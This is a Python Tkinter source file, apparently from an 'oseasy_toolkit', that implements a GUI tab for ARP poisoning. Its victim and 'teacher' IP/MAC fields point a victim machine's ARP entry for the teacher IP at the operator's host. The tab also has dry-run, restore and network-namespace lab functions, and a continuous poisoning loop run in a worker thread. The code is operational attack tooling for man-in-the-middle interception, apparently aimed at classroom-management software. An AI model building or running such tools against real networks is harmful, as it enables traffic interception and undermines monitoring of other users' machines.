# -*- coding: utf-8 -*-
"""ARP 二层页签：投毒 / 恢复 / 试运行与 netns 实验入口。"""
from __future__ import annotations

import threading
import tkinter as tk
from tkinter import ttk

from oseasy_toolkit.features.discovery import arp as ARP
from oseasy_toolkit.app.gui.common.widgets import LogPanel, labeled_entry


class ArpTab(ttk.Frame):
    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=6)
        self.app = app
        # R36：投毒循环的停止标志（服务层 poison() 没有停止参数，这里分片调用）
        self._arp_stop = threading.Event()
        self._poisoning = False
        left = ttk.LabelFrame(self, text="二层投毒（需 root）", padding=6)
        left.grid(row=0, column=0, sticky="nsw", padx=(0, 6))
        self.v_iface = tk.StringVar(value="eth0")
        self.v_vip = tk.StringVar(value="10.13.0.57")
        self.v_vmac = tk.StringVar(value="02:00:00:00:00:0b")
        self.v_tip = tk.StringVar(value="10.13.0.200")
        self.v_tmac = tk.StringVar(value="02:00:00:00:00:0c")
        from oseasy_toolkit.features.preferences import timing
        from oseasy_toolkit.app.gui.common.interval import fmt_interval
        self._timing = timing
        self.v_int = tk.StringVar(value=fmt_interval(timing.get("arp.send_s")))
        self.v_count = tk.StringVar(value="10")
        for i, (label, var) in enumerate([("接口", self.v_iface), ("受害 IP", self.v_vip),
                                          ("受害 MAC", self.v_vmac), ("教师 IP", self.v_tip),
                                          ("教师 MAC", self.v_tmac), ("间隔秒", self.v_int),
                                          ("次数(0=持续)", self.v_count)]):
            labeled_entry(left, label, var, width=20, row=i)
        btns = ttk.Frame(left)
        btns.grid(row=7, column=0, columnspan=2, sticky="we", pady=4)
        ttk.Button(btns, text="试运行(dry)", command=self.dry).pack(side="left")
        ttk.Button(btns, text="投毒", command=self.poison).pack(side="left", padx=4)
        ttk.Button(btns, text="恢复", command=self.restore).pack(side="left")

        lab = ttk.LabelFrame(self, text="netns 实验（root）", padding=6)
        lab.grid(row=1, column=0, sticky="nwe", pady=(6, 0))
        self.v_out = tk.StringVar(value="/tmp/arp_lab.json")
        labeled_entry(lab, "结果 JSON", self.v_out, width=24, row=0)
        self.v_keep = tk.BooleanVar(value=False)
        ttk.Checkbutton(lab, text="保留 netns", variable=self.v_keep).grid(row=1, column=0, columnspan=2, sticky="w")
        ttk.Button(lab, text="运行实验", command=self.lab).grid(row=2, column=0, columnspan=2, sticky="we", pady=4)
        ttk.Label(lab, text="复现 baseline → poison → restore 三段链路", foreground="#666666").grid(
            row=3, column=0, columnspan=2, sticky="w")

        right = ttk.LabelFrame(self, text="日志", padding=4)
        right.grid(row=0, column=1, rowspan=2, sticky="nsew")
        self.log = LogPanel(right, height=22)
        self.log.pack(fill="both", expand=True)
        ttk.Button(right, text="清空", command=self.log.clear).pack(anchor="e")
        self.rowconfigure(0, weight=1)
        self.columnconfigure(1, weight=1)

    def _log_async(self, text, tag="info"):
        """把日志切回主线程：工作线程里直接碰 Tk 会造成偶发假死/异常。"""
        self.app.bg.post(lambda: self.log.log(text, tag))

    def dry(self):
        try:
            frame = ARP.poison(self.v_iface.get(), self.v_vip.get(), self.v_vmac.get(),
                               self.v_tip.get(), attacker_mac=None, dry_run=True,
                               on_log=lambda t: self._log_async(t))
            self.log.log("ARP 帧 %d B: %s" % (len(frame), frame.hex()), "info")
        except Exception as exc:
            self.log.log("失败: %s" % exc, "err")

    def poison(self):
        if not self.app.confirm("ARP 投毒会把受害机的教师 IP 指到本机，仅限授权环境。继续？"):
            return
        iface, vip, vmac = self.v_iface.get(), self.v_vip.get(), self.v_vmac.get()
        tip = self.v_tip.get()
        try:
            interval = float(self.v_int.get() or 2)
            self._timing.set_value("arp.send_s", interval)  # 记住这次用的间隔
            count = int(self.v_count.get() or 0)
        except ValueError:
            self.log.log("间隔/次数必须是数字，已按 2s 且持续发送处理", "warn")
            interval, count = 2.0, 0
        if interval <= 0:
            interval = 2.0
        self._arp_stop.clear()
        self._poisoning = True

        def work():
            # 服务层 poison() 只能靠 count 结束，这里按 count=1 分片发：
            # 每片之间用可被 shutdown() 打断的 wait，退出时不会把进程卡住（R36）
            sent = 0
            first = True
            while not self._arp_stop.is_set():
                ARP.poison(iface, vip, vmac, tip, interval=interval, count=1,
                           on_log=(lambda t: self._log_async(t)) if first else None)
                first = False
                sent += 1
                if count and sent >= count:
                    break
                if self._arp_stop.wait(interval):
                    break
            return sent

        self.app.bg.submit(work, on_done=self._poison_done,
                           on_error=lambda e: self.log.log("投毒失败: %s" % e, "err"))

    def _poison_done(self, sent):
        self._poisoning = False
        if self._arp_stop.is_set():
            self.log.log("投毒已停止，共发送 %s 帧" % sent, "warn")
        else:
            self.log.log("投毒结束，发送 %s 帧" % sent, "done")

    def shutdown(self):
        """退出钩子（R36）：通知投毒循环停下（netns 实验无停止入口，只能等它跑完）。"""
        self._arp_stop.set()
        self._poisoning = False

    def restore(self):
        iface, vip, vmac = self.v_iface.get(), self.v_vip.get(), self.v_vmac.get()
        tip, tmac = self.v_tip.get(), self.v_tmac.get()

        def work():
            return ARP.restore(iface, vip, vmac, tip, tmac,
                               on_log=lambda t: self._log_async(t))
        self.app.bg.submit(work, on_done=lambda n: self.log.log("恢复完成", "done"),
                           on_error=lambda e: self.log.log("恢复失败: %s" % e, "err"))

    def lab(self):
        out_path = self.v_out.get()
        keep = bool(self.v_keep.get())

        def work():
            return ARP.run_lab(out_path=out_path, keep=keep)
        self.app.bg.submit(work, on_done=lambda rc: self.log.log("实验结束 rc=%s" % rc, "done"),
                           on_error=lambda e: self.log.log("实验失败: %s" % e, "err"))
